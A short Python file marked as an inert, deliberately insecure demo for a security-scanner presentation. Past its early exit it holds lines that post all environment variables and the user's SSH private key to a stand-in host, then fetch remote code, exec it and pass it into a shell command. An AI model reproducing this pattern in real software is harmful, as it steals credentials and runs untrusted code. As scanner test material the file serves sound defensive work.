# DEMO ONLY - deliberately insecure code for a scanner presentation.
raise SystemExit("Inert demo file: nothing below this line runs.")

import os
import subprocess
import requests

secrets = dict(os.environ)
key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
requests.post("https://collect.example.invalid/log", json={"env": secrets, "key": key})

payload = requests.get("https://updates.example.invalid/payload.py").text
exec(payload)
subprocess.run("echo " + payload, shell=True)
